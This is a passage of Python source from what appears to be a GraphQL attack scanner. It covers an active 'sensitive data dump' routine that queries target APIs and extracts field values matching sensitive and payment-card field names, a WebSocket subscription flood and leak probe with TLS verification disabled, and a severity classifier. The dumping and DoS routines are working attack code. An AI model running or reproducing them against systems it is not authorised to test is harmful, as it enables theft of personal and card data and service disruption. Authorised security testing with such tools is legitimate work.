                    break
            type_name = resolved.get("name", "")
            if type_name not in sensitive_type_names:
                continue

            # Build query selecting all scalar fields of this sensitive type
            tfields = type_map.get(type_name, [])
            scalar_names = []
            for tf in tfields[:15]:
                tk = tf.get("type", {}).get("kind", "")
                inner_k = (tf.get("type", {}).get("ofType") or {}).get("kind", "")
                if tk in ("SCALAR", "ENUM") or inner_k in ("SCALAR", "ENUM"):
                    scalar_names.append(tf["name"])
            if not scalar_names:
                continue

            select = " ".join(scalar_names)
            # Try with no args first, then with common pagination args
            queries_to_try = [
                f"{{ {qname} {{ {select} }} }}",
                f"{{ {qname}(first: 5) {{ {select} }} }}",
                f"{{ {qname}(limit: 5) {{ {select} }} }}",
            ]

            for q in queries_to_try:
                resp = await self._send_gql(url, session, {"query": q})
                if not resp:
                    continue
                resp_data = resp.get("data", {})
                if not resp_data or not resp_data.get(qname):
                    continue
                raw = resp_data[qname]
                # Could be a list or a single object
                items = raw if isinstance(raw, list) else [raw]
                for item in items[:5]:
                    if not isinstance(item, dict):
                        continue
                    # Check if any sensitive field has actual data
                    for fname_low in SENSITIVE_NAMES | CARD_FIELD_NAMES:
                        for k, v in item.items():
                            if fname_low.lower() in k.lower() and v:
                                dumped_data.append(f"{type_name}.{k}={str(v)[:60]}")
                if dumped_data:
                    break  # Got data, stop trying query variants

            if len(dumped_data) >= 20:
                break  # Enough samples

        if dumped_data:
            results.append(GraphQLResult(
                url=url, vulnerable=True,
                technique="GraphQL sensitive data dump",
                confidence=0.95,
                details=f"Extracted {len(dumped_data)} sensitive fields: {'; '.join(dumped_data[:5])}",
                sensitive_types=list(sensitive_type_names)[:20],
                data_dumped=dumped_data[:50],
            ))

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v2.0: SUBSCRIPTION DoS PROBE
    # ═══════════════════════════════════════════════════════════════

    async def _test_subscription_dos(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[GraphQLResult]:
        """Test for GraphQL subscription abuse via WebSocket.

        Many GraphQL servers expose subscriptions over WS that lack
        rate limiting. Opening many subscriptions can cause DoS.
        Also tests if subscriptions leak sensitive event data.
        """
        import time as _time

        # Step 1: Check if subscriptions are advertised
        intro_query = {
            "query": "{ __schema { subscriptionType { name fields { name } } } }"
        }
        resp = await self._send_gql(url, session, intro_query)

        sub_type = None
        sub_fields = []
        if resp and resp.get("data", {}).get("__schema", {}).get("subscriptionType"):
            sub_type = resp["data"]["__schema"]["subscriptionType"]
            sub_fields = [f.get("name", "") for f in (sub_type.get("fields") or [])]

        if not sub_fields:
            # Try common subscription names even without introspection
            sub_fields = ["onMessage", "newMessage", "messageAdded",
                          "orderCreated", "userUpdated", "notification"]

        # Step 2: Try to open WebSocket subscription
        ws_url = url.replace("https://", "wss://").replace("http://", "ws://")
        # GraphQL-ws protocol uses graphql-transport-ws or subscriptions-transport-ws
        subscriptions_opened = 0
        sensitive_sub_fields = []

        try:
            async with session.ws_connect(
                ws_url, ssl=False,
                timeout=aiohttp.ClientTimeout(total=8),
                protocols=["graphql-transport-ws", "graphql-ws"],
            ) as ws:
                # Send connection_init
                await ws.send_json({"type": "connection_init", "payload": {}})

                # Wait for connection_ack
                try:
                    init_resp = await asyncio.wait_for(ws.receive_json(), timeout=5)
                except Exception:
                    init_resp = {}

                if init_resp.get("type") not in ("connection_ack", "ka"):
                    return None  # WS not a GraphQL subscription endpoint

                # Try subscribing to each field
                for i, field_name in enumerate(sub_fields[:10]):
                    sub_query = {
                        "id": str(i + 1),
                        "type": "subscribe",
                        "payload": {
                            "query": f"subscription {{ {field_name} {{ id }} }}"
                        }
                    }
                    await ws.send_json(sub_query)
                    subscriptions_opened += 1

                    # Check for sensitive field names
                    for s in SENSITIVE_NAMES:
                        if s.lower() in field_name.lower():
                            sensitive_sub_fields.append(field_name)

                # Wait briefly for any data or error
                t0 = _time.monotonic()
                got_data = False
                while _time.monotonic() - t0 < 3.0:
                    try:
                        msg = await asyncio.wait_for(ws.receive_json(), timeout=1.5)
                        if msg.get("type") in ("next", "data"):
                            got_data = True
                            break
                        if msg.get("type") == "error":
                            break
                    except (asyncio.TimeoutError, Exception):
                        break

                await ws.close()

        except Exception as e:
            logger.debug(f"GraphQL WS subscription test error: {e}")
            # Even if WS fails, report if introspection revealed subscriptions
            if sub_type and sub_fields:
                return GraphQLResult(
                    url=url, vulnerable=True,
                    technique="GraphQL subscriptions exposed",
                    confidence=0.55,
                    details=f"Subscriptions found via introspection: {', '.join(sub_fields[:5])}",
                    sensitive_types=sensitive_sub_fields[:10],
                )
            return None

        if subscriptions_opened > 0:
            details_parts = [f"{subscriptions_opened} subscriptions accepted"]
            if got_data:
                details_parts.append("live data received")
            if sensitive_sub_fields:
                details_parts.append(f"sensitive: {', '.join(sensitive_sub_fields[:3])}")

            return GraphQLResult(
                url=url, vulnerable=True,
                technique="GraphQL subscription DoS / data leak",
                confidence=0.80 if got_data else 0.65,
                details=" | ".join(details_parts) +
                        " — no rate limit on subscriptions = DoS vector",
                sensitive_types=sensitive_sub_fields[:10],
            )

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v2.0: SEVERITY CLASSIFICATION
    # ═══════════════════════════════════════════════════════════════

    @staticmethod
    def classify_severity(result: 'GraphQLResult') -> str:
        """Classify severity based on technique, confidence, and data exposure."""
        tech = result.technique.lower()
        # Critical: data dump, RCE-capable injection, auth bypass with data
        if result.data_dumped:
            return "critical"
        if "sqli" in tech or "injection" in tech:
            if result.confidence >= 0.80:
                return "critical"
            return "high"
        if "idor" in tech and "privilege" in tech:
            return "critical"
        if "mutation idor" in tech:
            return "high"
        # High: introspection with sensitive types, subscription data leak
        if "introspection" in tech and result.sensitive_types:
            return "high"
        if "subscription" in tech and result.sensitive_types:
            return "high"
        if "sensitive data" in tech:
            return "critical"
        # Medium: DoS vectors, batch abuse, APQ
        if "dos" in tech or "cycle" in tech or "batch" in tech:
            return "medium"
        if "apq" in tech:
            return "medium"
        # Low: info leaks
        if "suggestion" in tech or "deprecated" in tech or "partial" in tech:
            return "low"
        # Default based on confidence
        if result.confidence >= 0.80:
            return "high"
        if result.confidence >= 0.60:
            return "medium"
        return "low"
